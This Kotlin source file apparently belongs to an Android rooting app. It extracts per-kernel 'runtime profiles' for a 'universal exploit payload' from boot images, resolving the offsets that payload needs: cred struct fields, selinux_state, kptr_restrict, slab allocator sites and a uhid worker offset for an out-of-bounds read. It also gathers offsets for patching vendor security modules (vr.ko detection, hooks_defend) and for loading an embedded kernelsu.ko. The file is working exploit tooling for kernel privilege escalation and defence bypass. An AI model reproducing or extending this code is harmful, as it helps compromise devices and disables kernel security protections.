package com.uarelevate.app.elevate

import com.uarelevate.app.boot.Bin
import com.uarelevate.app.boot.ByteSearch
import com.uarelevate.app.boot.BtfParser
import com.uarelevate.app.boot.KallsymsParser
import com.uarelevate.app.boot.BootImage
import com.uarelevate.app.boot.BootImageLoader
import com.uarelevate.app.boot.VendorBootParser

import android.content.Context
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import java.io.BufferedInputStream
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.InputStream
import java.util.zip.Deflater
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream

/**
 * Turns a boot image into the runtime profile consumed by the universal
 * exploit payload. Everything happens offline on the device; nothing is
 * executed here.
 */
class CveOfflineAnalyzer(private val context: Context) {

    data class Check(
        val id: String,
        val ok: Boolean,
        val required: Boolean,
        val detail: String,
    )

    enum class ProfileSource { BUILTIN, SAVED }

    data class ProfileEntry(
        val release: String,
        val source: ProfileSource,
        /** 支持设备列表里的机型名称；不在列表中时为空。 */
        val label: String? = null,
    )

    data class Result(
        val release: String?,
        val constants: CveConstants?,
        val checks: List<Check>,
        val log: List<String>,
        val referenceMatch: Boolean?,
        val error: String?,
    ) {
        val ok: Boolean
            get() = constants != null && checks.filter { it.required }.all { it.ok }
    }

    suspend fun analyze(file: File, vendorBoot: File? = null): Result =
        withContext(Dispatchers.IO) { run(file, vendorBoot) }

    suspend fun builtInProfileFor(release: String): CveConstants? = withContext(Dispatchers.IO) {
        // Profile files are named after the exact kernel release, so the
        // device kernel selects its profile without any extra mapping.
        readProfile(fileName(release), parseSymbols = false)
    }

    /** Asset path of the built-in profile for [release], for direct push. */
    fun builtInProfileAsset(release: String): String = "$PROFILE_DIR/${fileName(release)}"

    /** File of a saved profile, so the executor can push it without re-serializing. */
    fun savedProfileFile(release: String): File = File(localProfileDir(), fileName(release))

    private fun readProfile(name: String, parseSymbols: Boolean = true): CveConstants? = runCatching {
        context.assets.open("$PROFILE_DIR/$name").bufferedReader().use {
            CveConstants.parse(it.readText(), parseSymbols)
        }
    }.getOrNull()

    /**
     * Release of a built-in profile without parsing the whole file.  The
     * profile list only needs the header, so the list stays responsive.
     */
    private fun builtInRelease(name: String): String? = runCatching {
        context.assets.open("$PROFILE_DIR/$name").bufferedReader().use { reader ->
            val head = StringBuilder(8192)
            val buf = CharArray(4096)
            while (head.length < 8192) {
                val n = reader.read(buf)
                if (n <= 0) break
                head.append(buf, 0, n)
            }
            RELEASE.find(head)?.groupValues?.get(1)
        }
    }.getOrNull()

    /** Profiles extracted from a boot image earlier, kept across restarts.
     *  Only kernels listed in `devices.json` are exposed. */
    suspend fun profiles(): List<ProfileEntry> = withContext(Dispatchers.IO) {
        val saved = localProfileFiles().mapNotNull { localRelease(it) }.toSet()
        val builtIn = assetConfNames().mapNotNull { builtInRelease(it) }.toSet()

        // 清单内的项按 devices.json 的顺序；用户自行导入的其它内核追加在后。
        val listed = CveSupportedDevices.load(context).mapNotNull { device ->
            val source = when (device.kernel) {
                in saved -> ProfileSource.SAVED
                in builtIn -> ProfileSource.BUILTIN
                else -> return@mapNotNull null
            }
            ProfileEntry(device.kernel, source, device.label)
        }
        val extra = saved
            .filter { release -> listed.none { it.release == release } }
            .sorted()
            .map { ProfileEntry(it, ProfileSource.SAVED) }
        listed + extra
    }

    data class ImportSummary(
        val added: Int,
        val replaced: Int,
        val skipped: Int,
        /** 因 `schema` 版本不匹配而被拒绝的条目数（不写入本地）。 */
        val versionMismatch: Int = 0,
    )

    /** 把本地保存的配置打包成 zip；没有可导出的配置时返回 0。 */
    suspend fun exportSavedProfilesZip(target: File): Int = withContext(Dispatchers.IO) {
        val files = localProfileFiles()
        if (files.isEmpty()) return@withContext 0
        ZipOutputStream(target.outputStream().buffered()).use { zip ->
            zip.setLevel(Deflater.BEST_COMPRESSION)
            files.forEach { file ->
                zip.putNextEntry(ZipEntry(file.name))
                file.inputStream().buffered().use { it.copyTo(zip) }
                zip.closeEntry()
            }
        }
        files.size
    }

    /** 从 zip 中直接提取 JSON 配置；只校验条目名、头部 release、大小与压缩包完整性。 */
    suspend fun importProfilesZip(source: InputStream): ImportSummary =
        withContext(Dispatchers.IO) {
            var added = 0
            var replaced = 0
            var skipped = 0
            var versionMismatch = 0
            var total = 0
            val dir = localProfileDir().apply { mkdirs() }
            ZipInputStream(BufferedInputStream(source)).use { zip ->
                while (true) {
                    val entry = zip.nextEntry ?: break
                    val name = entry.name.substringAfterLast('/').substringAfterLast('\\')
                    if (entry.isDirectory || !name.endsWith(".json", ignoreCase = true) ||
                        name == ".."
                    ) {
                        skipped++
                        zip.closeEntry()
                        continue
                    }
                    val bytes = readLimited(zip, MAX_PROFILE_BYTES)
                    if (bytes == null || total + bytes.size > MAX_TOTAL_BYTES) {
                        skipped++
                        zip.closeEntry()
                        continue
                    }
                    total += bytes.size
                    val head = String(bytes, 0, minOf(bytes.size, 8192), Charsets.UTF_8)
                    // 版本严格匹配：schema 缺失或不同一律不导入。
                    if (CveConstants.schemaOf(head) != CveConstants.SCHEMA) {
                        versionMismatch++
                        skipped++
                        zip.closeEntry()
                        continue
                    }
                    val release = RELEASE.find(head)?.groupValues?.get(1)?.trim()
                    if (release.isNullOrBlank()) {
                        skipped++
                        zip.closeEntry()
                        continue
                    }
                    val file = File(dir, fileName(release))
                    if (file.exists()) replaced++ else added++
                    file.writeBytes(bytes)
                    zip.closeEntry()
                }
            }
            ImportSummary(added, replaced, skipped, versionMismatch)
        }

    /**
     * 导入单个外部 profile（`.json` 文本）：与 zip 分支同样先校验 `schema` 与
     * 头部 `release`，再完整解析一次确认 payload 可用；解析失败不会落盘。
     * 这样从别处（例如 PC 上的 `extract_profile.py` 或另一台设备）导出的
     * 单文件配置可以直接导入，无需先打包成 zip。
     */
    suspend fun importProfileJson(text: String): ImportSummary = withContext(Dispatchers.IO) {
        if (text.toByteArray(Charsets.UTF_8).size > MAX_PROFILE_BYTES) {
            return@withContext ImportSummary(0, 0, 1, 0)
        }
        val head = text.take(8192)
        if (CveConstants.schemaOf(head) != CveConstants.SCHEMA) {
            return@withContext ImportSummary(0, 0, 0, 1)
        }
        val release = RELEASE.find(head)?.groupValues?.get(1)?.trim()
        if (release.isNullOrBlank()) {
            return@withContext ImportSummary(0, 0, 1, 0)
        }
        // 先确认整份配置能被解析，再写入；避免把损坏的文件放进列表。
        val parsed = runCatching { CveConstants.parse(text) }.getOrNull()
        if (parsed == null || parsed.release != release) {
            return@withContext ImportSummary(0, 0, 1, 0)
        }
        val dir = localProfileDir().apply { mkdirs() }
        val file = File(dir, fileName(release))
        val replaced = file.exists()
        file.writeText(text)
        ImportSummary(if (replaced) 0 else 1, if (replaced) 1 else 0, 0, 0)
    }

    /**
     * 读取某个配置的完整 JSON 文本（内置资产或本地已保存），供单文件导出使用。
     * 返回原始文本，因此内置 profile 也能原样导出。
     */
    suspend fun profileJson(release: String, source: ProfileSource): String? =
        withContext(Dispatchers.IO) {
            when (source) {
                ProfileSource.SAVED ->
                    runCatching { savedProfileFile(release).readText() }.getOrNull()

                ProfileSource.BUILTIN -> runCatching {
                    context.assets.open("$PROFILE_DIR/${fileName(release)}")
                        .bufferedReader().use { it.readText() }
                }.getOrNull()
            }
        }

    private fun readLimited(input: InputStream, max: Int): ByteArray? {
        val out = ByteArrayOutputStream()
        val buffer = ByteArray(64 * 1024)
        var total = 0
        while (true) {
            val n = input.read(buffer)
            if (n < 0) break
            total += n
            if (total > max) return null
            out.write(buffer, 0, n)
        }
        return out.toByteArray()
    }

    suspend fun saveProfile(constants: CveConstants): Boolean = withContext(Dispatchers.IO) {
        runCatching {
            val json = constants.toProfileJson()
            val name = fileName(constants.release)
            // If this analysis reproduces the bundled profile byte-for-byte,
            // the built-in entry already covers it; avoid a duplicate 1.9 MB file.
            val builtIn = runCatching {
                context.assets.open("$PROFILE_DIR/$name").use {
                    String(it.readBytes(), Charsets.UTF_8)
                }
            }.getOrNull()
            val file = File(localProfileDir(), name)
            if (builtIn == json) {
                file.delete()
                false
            } else {
                file.parentFile?.mkdirs()
                file.writeText(json)
                true
            }
        }.getOrDefault(false)
    }

    suspend fun loadProfile(entry: ProfileEntry): CveConstants? = withContext(Dispatchers.IO) {
        when (entry.source) {
            ProfileSource.SAVED -> localProfileFiles()
                .firstNotNullOfOrNull {
                    readLocalProfile(it, parseSymbols = false)?.takeIf { c -> c.release == entry.release }
                }

            ProfileSource.BUILTIN -> readProfile(fileName(entry.release), parseSymbols = false)
        }
    }

    private fun localProfileDir(): File = File(context.filesDir, "profiles")

    private fun localProfileFiles(): List<File> =
        localProfileDir().listFiles { file -> file.isFile && file.name.endsWith(".json") }
            ?.toList()
            .orEmpty()

    private fun readLocalProfile(file: File, parseSymbols: Boolean = true): CveConstants? = runCatching {
        CveConstants.parse(file.readText(), parseSymbols)
    }.getOrNull()

    /** Release header of a saved profile, without parsing its 35k symbols. */
    private fun localRelease(file: File): String? = runCatching {
        file.bufferedReader().use { reader ->
            val head = StringBuilder(8192)
            val buf = CharArray(4096)
            while (head.length < 8192) {
                val n = reader.read(buf)
                if (n <= 0) break
                head.append(buf, 0, n)
            }
            RELEASE.find(head)?.groupValues?.get(1)
        }
    }.getOrNull()

    private fun assetConfNames(): List<String> =
        runCatching { context.assets.list(PROFILE_DIR).orEmpty().toList() }
            .getOrDefault(emptyList())
            .filter { it.endsWith(".json") }

    private fun fileName(release: String): String = "${release.replace('/', '_')}.json"

    /** Parse only the built-in profile matching [release]; the other assets
     *  are not touched, so analysis does not read 4 × 35k symbols. */
    private fun builtInProfile(release: String): CveConstants? =
        readProfile(fileName(release), parseSymbols = false)

    private fun run(file: File, vendorBoot: File?): Result {
        val log = ArrayList<String>()
        val checks = ArrayList<Check>()
        fun log(line: String) {
            log += line
        }

        val image = try {
            BootImageLoader.load(file, ::log)
        } catch (e: Exception) {
            log("[boot] ${e.message}")
            return Result(null, null, checks, log, null, e.message ?: "boot image error")
        }

        val release = image.release
        checks += Check(
            id = "release-supported",
            ok = release != null &&
                (release.startsWith("5.15.") || release.startsWith("5.10.")),
            required = true,
            detail = release ?: "unknown",
        )

        val parser = KallsymsParser(image.kernel, ::log)
        try {
            parser.parse()
        } catch (e: Exception) {
            log("[ksym] ${e.message}")
            return Result(release, null, checks, log, null, e.message ?: "kallsyms error")
        }
        val syms = parser.syms
        val imageBase = parser.relativeBase

        val workerSymbol = "uhid_device_add_worker.cfi_jt"
        val evdevJtSymbol = "evdev_events.cfi_jt"
        val requiredSymbols = listOf(
            workerSymbol,
            "evdev_events",
            evdevJtSymbol,
            "selinux_blob_sizes",
            "selinux_state",
            "kptr_restrict",
        )
        requiredSymbols.forEach { name ->
            val value = syms[name]
            checks += Check(
                id = "sym:$name",
                ok = value != null,
                required = true,
                detail = value?.let { "0x${java.lang.Long.toHexString(it)}" } ?: "missing",
            )
        }
        val missing = requiredSymbols.filter { syms[it] == null }
        if (missing.isNotEmpty()) {
            log("[ksym] missing: ${missing.joinToString()}")
            return Result(release, null, checks, log, null, "required symbols not found")
        }

        // cred_init() passes sizeof(struct cred) to kmem_cache_create() in x1.
        // BTF can under-report structs ending in an anonymous union, so prefer
        // the compiled MOVZ immediate and fall back to BTF/static layout.
        fun cacheObjectSize(fallback: Int): Int {
            val address = syms["cred_init"] ?: return fallback
            val start = (address - imageBase).toInt()
            if (start < 0 || start + 0x200 > image.kernel.size) return fallback
            for (i in 0 until 0x200 step 4) {
                val word = (image.kernel[start + i].toInt() and 0xFF) or
                    ((image.kernel[start + i + 1].toInt() and 0xFF) shl 8) or
                    ((image.kernel[start + i + 2].toInt() and 0xFF) shl 16) or
                    ((image.kernel[start + i + 3].toInt() and 0xFF) shl 24)
                if ((word and 0x7F800000) == 0x52800000) {
                    val register = word and 31
                    val immediate = (word ushr 5) and 0xFFFF
                    if (register == 1 && immediate in 0x80..0x200) return immediate
                }
            }
            return fallback
        }

        val is510 = release?.startsWith("5.10.") == true
        val btf = BtfParser(image.kernel).findStructs(REQUIRED_STRUCTS)
        val vrFuncsOff: Int
        val moduleCoreBaseOff: Int
        val structOffsets: CveStructOffsets
        if (btf != null) {
            val cred = btf.getValue("cred")
            val input = btf.getValue("input_dev")
            val uhid = btf.getValue("uhid_device")
            val avc = btf.getValue("avc_node")
            val avcEntry = btf.getValue("avc_entry")
            val avDecision = btf.getValue("av_decision")
            val work = btf.getValue("work_struct")
            // struct tracepoint decides where __tracepoint_sys_exit->funcs lives.
            // It is a layout fact of this image, never a default.
            val tracepoint = BtfParser(image.kernel).findStructs(setOf("tracepoint"))
                ?.getValue("tracepoint")
            vrFuncsOff = tracepoint?.members?.get("funcs") ?: -1
            checks += Check(
                id = "btf:tracepoint.funcs",
                ok = vrFuncsOff > 0,
                required = true,
                detail = if (vrFuncsOff > 0) {
                    "0x${Integer.toHexString(vrFuncsOff)}"
                } else {
                    "struct tracepoint.funcs not found"
                },
            )
            if (vrFuncsOff <= 0) {
                log("[btf] tracepoint.funcs not found; refusing to guess vr_funcs_off")
                return Result(release, null, checks, log, null, "tracepoint layout not resolved")
            }
            // struct module decides where core_layout.base lives; the payload
            // passes it to vrpatch so the module finds vr via find_module()
            // instead of reading /proc/modules.
            val moduleStructs = BtfParser(image.kernel)
                .findStructs(setOf("module", "module_layout"))
            val moduleCoreLayout = moduleStructs?.get("module")?.members?.get("core_layout") ?: -1
            val moduleLayoutBase = moduleStructs?.get("module_layout")?.members?.get("base") ?: -1
            moduleCoreBaseOff = if (moduleCoreLayout >= 0 && moduleLayoutBase >= 0) {
                moduleCoreLayout + moduleLayoutBase
            } else {
                0
            }
            fun member(struct: BtfParser.StructInfo, name: String): Int? = struct.members[name]
            // avc_node -> ae (avc_entry) -> avd (av_decision) -> flags.
            val avcFlags = (member(avc, "ae") ?: -1) +
                (member(avcEntry, "avd") ?: -1) +
                (member(avDecision, "flags") ?: -1)
            // The wacom OOB read base is input_buf + 8 (size@+4, data@+6, then
            // the 2-byte report prefix); worker.func is worker + work_struct.func.
            val workerWord = (member(uhid, "worker") ?: -1) +
                (member(work, "func") ?: -1) -
                ((member(uhid, "input_buf") ?: -1) + 8)
            val workerIndex = if (workerWord >= 0 && workerWord % 4 == 0) workerWord / 4 else -1
            structOffsets = CveStructOffsets(
                credSize = cacheObjectSize(cred.size),
                credUid = member(cred, "uid") ?: -1,
                credEuid = member(cred, "euid") ?: -1,
                credSgid = member(cred, "sgid") ?: -1,
                credFsuid = member(cred, "fsuid") ?: -1,
                credCapInheritable = member(cred, "cap_inheritable") ?: -1,
                credCapPermitted = member(cred, "cap_permitted") ?: -1,
                credCapEffective = member(cred, "cap_effective") ?: -1,
                credCapBset = member(cred, "cap_bset") ?: -1,
                credCapAmbient = member(cred, "cap_ambient") ?: -1,
                inputEvbit = member(input, "evbit") ?: -1,
                inputSwbit = member(input, "swbit") ?: -1,
                inputSw = member(input, "sw") ?: -1,
                inputEvent = member(input, "event") ?: -1,
                inputGrab = member(input, "grab") ?: -1,
                inputNumVals = member(input, "num_vals") ?: -1,
                inputMaxVals = member(input, "max_vals") ?: -1,
                inputVals = member(input, "vals") ?: -1,
                uhidWaitq = member(uhid, "waitq") ?: -1,
                uhidWorkerIndex = workerIndex,
                avcNodeSize = avc.size,
                avcFlags = avcFlags,
                // LSM cred blob allocation size bounds, measured (trace filter).
                blobReqMin = 0x18,
                blobReqMax = 0x20,
                // Kernel ABI: arm64 4K pages, 2M-aligned allocator sites.
                pageSize = 0x1000,
                siteLowMask = 0x1fffff,
            )
            if (avcFlags < 0 || workerIndex <= 0) {
                checks += Check("btf-extra", false, true, "avc_flags=$avcFlags worker_idx=$workerIndex")
                log("[btf] avc/uhid layout not resolved")
                return Result(release, null, checks, log, null, "avc/uhid layout not resolved")
            }
            checks += Check(
                id = "btf-layout",
                ok = structOffsets.credEuid > 0 && structOffsets.inputVals > 0 && structOffsets.uhidWaitq > 0,
                required = true,
                detail = "cred=0x${Integer.toHexString(cred.size)} input=0x${Integer.toHexString(input.size)}",
            )
        } else if (is510) {
            log("[btf] required structs not found; using static 5.10 layout")
            checks += Check("btf", true, false, "no BTF; static 5.10 layout")
            vrFuncsOff = 0x40
            moduleCoreBaseOff = 0
            structOffsets = CveStructOffsets.UPSTREAM_5_10.copy(
                credSize = cacheObjectSize(CveStructOffsets.UPSTREAM_5_10.credSize),
            )
            checks += Check(
                id = "btf-layout",
                ok = true,
                required = true,
                detail = "cred=0xb0 input_vals=0x5e8 worker=0x8f0",
            )
        } else {
            checks += Check("btf", false, true, "BTF structs not found")
            log("[btf] required structs not found")
            return Result(release, null, checks, log, null, "BTF structs not found")
        }
        val referenceLayout = when {
            is510 -> CveStructOffsets.UPSTREAM_5_10
            else -> CveStructOffsets.UPSTREAM_5_15
        }
        val layoutProblems = structOffsets.differencesFrom(referenceLayout)
        checks += Check(
            id = "abi-layout",
            ok = layoutProblems.isEmpty(),
            required = false,
            detail = if (layoutProblems.isEmpty()) {
                when {
                    is510 -> "matches static 5.10 layout"
                    else -> "matches upstream 5.15 layout"
                }
            } else {
                layoutProblems.joinToString("; ")
            },
        )

        // AllocSiteScanner only accepts allocator names (kmalloc/kmem_cache_*)
        // plus kfree for the slot-release site, so the reverse map can stay
        // small instead of carrying all 192k symbols.
        val namesByAddress = HashMap<Long, String>(1024)
        syms.forEach { (name, address) ->
            if (AllocSiteScanner.isCredAllocator(name) || name == "kfree") {
                namesByAddress.putIfAbsent(address, name)
            }
        }

        fun siteCheck(
            id: String,
            functionName: String,
            matcher: (String) -> Boolean,
        ): AllocSiteScanner.Site? {
            val address = syms[functionName]
            if (address == null) {
                checks += Check(id, false, true, "$functionName not found")
                return null
            }
            val site = AllocSiteScanner.find(
                data = image.kernel,
                imageBase = imageBase,
                functionAddress = address,
                namesByAddress = namesByAddress,
                matcher = matcher,
            )
            checks += Check(
                id = id,
                ok = site != null,
                required = true,
                detail = site?.let { "${it.targetName} -> 0x${java.lang.Long.toHexString(it.low21)}" }
                    ?: "allocator call not found in $functionName",
            )
            return site
        }

        val credSite = siteCheck("site-cred", "prepare_creds", AllocSiteScanner::isCredAllocator)
        val blobFunction = if (syms.containsKey("lsm_cred_alloc")) "lsm_cred_alloc" else "security_prepare_creds"
        val blobSite = siteCheck("site-blob", blobFunction, AllocSiteScanner::isCredAllocator)
        val avcSite = siteCheck("site-avc", "avc_alloc_node", AllocSiteScanner::isCacheAllocator)

        if (credSite == null || blobSite == null || avcSite == null) {
            return Result(release, null, checks, log, null, "allocator sites not resolved")
        }

        val relinkSymbols = buildRelinkSymbols(syms, parser.globals, is510) { log(it) }
        val constants = CveConstants(
            release = release ?: "",
            uhidWorker = syms.getValue(workerSymbol),
            evdevEvents = syms.getValue("evdev_events"),
            evdevEventsJt = syms.getValue(evdevJtSymbol),
            selinuxBlobSizes = syms.getValue("selinux_blob_sizes"),
            selinuxState = syms.getValue("selinux_state"),
            kptrRestrict = syms.getValue("kptr_restrict"),
            credSiteLow21 = credSite.low21,
            blobSiteLow21 = blobSite.low21,
            avcSiteLow21 = avcSite.low21,
            structs = structOffsets,
            vrFuncsOff = vrFuncsOff,
            // 5.10's vr.ko watches initcall_finish, not sys_exit.
            vrTracepoint = if (is510) syms["__tracepoint_initcall_finish"] ?: 0L else 0L,
            // boot.img carries no vr.ko: filled from vendor_boot's vr.ko or a
            // release-exact verified profile below. 0 disables vrpatch.
            vrDetectOff = 0,
            vrCredOff = 0,
            moduleCoreBaseOff = moduleCoreBaseOff,
            // 单一符号表：vrpatch/hdpatch 与内嵌 kernelsu.ko 都从这张全局
            // 符号表取链接时地址，profile 中不再有重复的 patch.syms 组。
            // 与 extract_profile.py 的全量输出保持一致（只保留 kallsyms
            // 类型为大写字母的全局符号）。
            relinkSymbols = relinkSymbols,
            // 同一份 profile 也带 99235 引擎要的锚点；缺符号时该方案自动不可用。
            engine = CveEngineProfile.fromSymbols(syms, is510).also {
                log("[99235] engine profile ${if (it != null) "collected" else "unavailable"}")
            },
        )
        log("[cfg] release=${constants.release} cred_size=0x${Integer.toHexString(structOffsets.credSize)}")

        val reference = builtInProfile(constants.release)
        val referenceMatch = reference?.let {
            it.uhidWorker == constants.uhidWorker &&
                it.evdevEvents == constants.evdevEvents &&
                it.evdevEventsJt == constants.evdevEventsJt &&
                it.selinuxBlobSizes == constants.selinuxBlobSizes &&
                it.selinuxState == constants.selinuxState &&
                it.kptrRestrict == constants.kptrRestrict &&
                it.credSiteLow21 == constants.credSiteLow21 &&
                it.blobSiteLow21 == constants.blobSiteLow21 &&
                it.avcSiteLow21 == constants.avcSiteLow21 &&
                it.structs == constants.structs &&
                it.vrFuncsOff == constants.vrFuncsOff &&
                it.vrTracepoint == constants.vrTracepoint
        }
        // boot.img 本身不含 vr.ko；与 extract_profile.py 一致，没有
        // vendor_boot 输入时一律关闭 vrpatch，不从内置 profile 采纳偏移。
        var effective = constants
        if (vendorBoot == null) {
            log("[vr] no vendor_boot input; vrpatch stays off (offsets unverified)")
        }
        // The on-device equivalent of `extract_profile.py --vendor-boot`:
        // hooks_defend.ko proves the gate exists and supplies the three hd_*
        // sites; vr.ko supplies the detect()/cred-check offsets. The image is
        // authoritative, so a missing fingerprint leaves that stage off.
        if (vendorBoot != null && !is510) {
            val modules = try {
                VendorBootParser.findModules(vendorBoot, ::log)
            } catch (e: Exception) {
                log("[vendor_boot] ${e.message}; hd/gate/vr stages left off")
                null
            }
            val sites = modules?.hdSites
            if (sites != null) {
                effective = effective.copy(
                    gateKprobeTable = syms["kprobe_table"] ?: 0L,
                    gateLoadModule = syms["load_module"] ?: 0L,
                    gateModuleNotifyList = syms["module_notify_list"] ?: 0L,
                    hdStoreOff = sites[0].off,
                    hdOff2 = sites[1].off,
                    hdOff3 = sites[2].off,
                    hdExpect0 = sites[0].insn0,
                    hdExpect1 = sites[0].insn1,
                    hdExpect20 = sites[1].insn0,
                    hdExpect21 = sites[1].insn1,
                    hdExpect30 = sites[2].insn0,
                    hdExpect31 = sites[2].insn1,
                )
                log("[gate] hooks_defend present; module-load gate from image kallsyms")
                log(
                    "[hd] restore stores: " +
                        sites.joinToString { "0x${java.lang.Long.toHexString(it.off)}" },
                )
            }
            val detect = modules?.vrDetectOff
            val cred = modules?.vrCredOff
            if (detect != null && cred != null) {
                effective = effective.copy(vrDetectOff = detect, vrCredOff = cred)
                log(
                    "[vr] detect_off=0x${Integer.toHexString(detect)} " +
                        "cred_off=0x${Integer.toHexString(cred)} from vendor_boot vr.ko",
                )
            } else {
                effective = effective.copy(vrDetectOff = 0, vrCredOff = 0)
            }
        } else if (vendorBoot != null) {
            log("[vr] 5.10: initcall_finish W1c only; vrpatch/hd/gate off")
        }
        return Result(
            release = release,
            constants = effective,
            checks = checks,
            log = log,
            referenceMatch = referenceMatch,
            error = null,
        )
    }

    /**
     * Same symbol set as `extract_profile.py`: every global (uppercase kallsyms
     * type) plus the undefined imports of vrpatch.ko/hdpatch-*.ko, which are
     * force-added even if their kallsyms type is not uppercase.
     */
    private fun buildRelinkSymbols(
        syms: Map<String, Long>,
        globals: Map<String, Long>,
        is510: Boolean,
        log: (String) -> Unit,
    ): Map<String, Long> {
        val merged = LinkedHashMap<String, Long>(globals.size + 16)
        merged.putAll(globals)
        for (asset in listOf(
            CveAssets.VRPATCH,
            CveAssets.HDPATCH_5_15,
        )) {
            for (name in moduleImports(asset, log)) {
                if (merged.containsKey(name)) continue
                val address = syms[name]
                if (address == null) {
                    log("[patch] warning: $name missing from kallsyms")
                    continue
                }
                merged[name] = address
            }
        }
        // 5.10 的 kernelsu.ko 引用这两个 arm64 cache helper；本机内核把它们
        // 内联后没有同名全局符号，映射到语义等价的导出函数（与 extract_profile.py
        // 的 is_510 分支一致）。
        if (is510) {
            for ((alias, real) in listOf(
                "caches_clean_inval_pou" to "__clean_dcache_area_pou",
                "dcache_clean_inval_poc" to "__clean_dcache_area_poc",
            )) {
                if (!merged.containsKey(alias) && merged.containsKey(real)) {
                    merged[alias] = merged.getValue(real)
                }
            }
        }
        return merged
    }

    /** Undefined symbols (.symtab entries with st_shndx == 0) of a module. */
    private fun moduleImports(asset: String, log: (String) -> Unit): List<String> {
        val label = asset.substringAfterLast('/')
        val data = try {
            context.assets.open(asset).use { it.readBytes() }
        } catch (e: Exception) {
            log("[patch] $label not found; skipped")
            return emptyList()
        }
        if (data.size < 64 || data[0] != 0x7f.toByte() ||
            data[1] != 'E'.code.toByte() || data[2] != 'L'.code.toByte() ||
            data[3] != 'F'.code.toByte() || data[4] != 2.toByte() ||
            data[5] != 1.toByte()
        ) {
            log("[patch] $label is not a 64-bit little-endian ELF; skipped")
            return emptyList()
        }
        val buf = java.nio.ByteBuffer.wrap(data)
            .order(java.nio.ByteOrder.LITTLE_ENDIAN)
        fun u16(offset: Int): Int =
            if (offset >= 0 && offset + 2 <= data.size) buf.getShort(offset).toInt() and 0xFFFF else 0
        fun u32(offset: Int): Long =
            if (offset >= 0 && offset + 4 <= data.size) buf.getInt(offset).toLong() and 0xFFFFFFFFL else 0L
        fun u64(offset: Int): Long =
            if (offset >= 0 && offset + 8 <= data.size) buf.getLong(offset) else 0L

        val shoff = u64(0x28)
        val shentsize = u16(0x3A)
        val shnum = u16(0x3C)
        if (shoff <= 0 || shentsize < 64 || shnum <= 0 ||
            shoff + shnum.toLong() * shentsize > data.size
        ) {
            log("[patch] $label has no usable section table; skipped")
            return emptyList()
        }

        data class Section(
            val type: Int,
            val offset: Long,
            val size: Long,
            val link: Int,
            val entsize: Long,
        )
        val sections = (0 until shnum).map { i ->
            val offset = (shoff + i.toLong() * shentsize).toInt()
            Section(
                type = u32(offset + 4).toInt(),
                offset = u64(offset + 0x18),
                size = u64(offset + 0x20),
                link = u32(offset + 0x28).toInt(),
                entsize = u64(offset + 0x38),
            )
        }
        val names = ArrayList<String>()
        for (section in sections) {
            if (section.type != 2 || section.link !in sections.indices) continue  // SHT_SYMTAB
            val strtab = sections[section.link]
            val entsize = if (section.entsize > 0) section.entsize.toInt() else 24
            if (entsize < 24) continue
            for (i in 0 until section.size / entsize) {
                val offset = section.offset + i * entsize
                if (offset < 0 || offset + 24 > data.size) break
                val nameOffset = u32(offset.toInt()).toInt()
                val shndx = u16(offset.toInt() + 6)
                if (shndx != 0 || nameOffset == 0) continue
                val start = strtab.offset + nameOffset
                if (start < 0 || start >= data.size) continue
                var end = start.toInt()
                while (end < data.size && data[end] != 0.toByte()) end++
                if (end >= data.size) continue
                names += String(data, start.toInt(), end - start.toInt(), Charsets.US_ASCII)
            }
        }
        return names
    }

    companion object {
        internal const val PROFILE_DIR = CveAssets.PROFILES
        private const val MAX_PROFILE_BYTES = 16 * 1024 * 1024
        private const val MAX_TOTAL_BYTES = 128 * 1024 * 1024
        private val RELEASE = Regex("\"release\"\\s*:\\s*\"([^\"]*)\"")
        private val REQUIRED_STRUCTS = setOf(
            "cred", "input_dev", "uhid_device", "avc_node",
            "avc_entry", "av_decision", "work_struct",
        )
    }
}
